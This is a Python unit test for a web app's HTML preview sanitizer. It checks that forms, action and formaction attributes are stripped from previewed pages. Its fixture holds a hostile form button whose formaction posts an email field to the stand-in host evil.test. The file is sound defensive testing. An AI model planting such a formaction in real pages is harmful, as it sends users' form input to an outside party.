"""The Workbench preview sets <base href=iu.de>: a relative form would post to iu.de. The
preview keeps no form, no action and no formaction, so nothing in it can submit anywhere
(app/data.py drops <form> with the other active tags; this test guards that)."""
from app.data import preview_html

PAGE = ("<html><head></head><body><form action='/lead' method='post'><input name='email'>"
        "<button formaction='https://evil.test/x' type='submit'>Senden</button></form>"
        "<form><input name='q'></form></body></html>")


def test_plant_preview_form_has_no_action():
    out = preview_html(PAGE, "https://www.iu.de/bachelor/x/", [])
    low = out.lower()
    assert "<form" not in low and "action=" not in low and "formaction" not in low
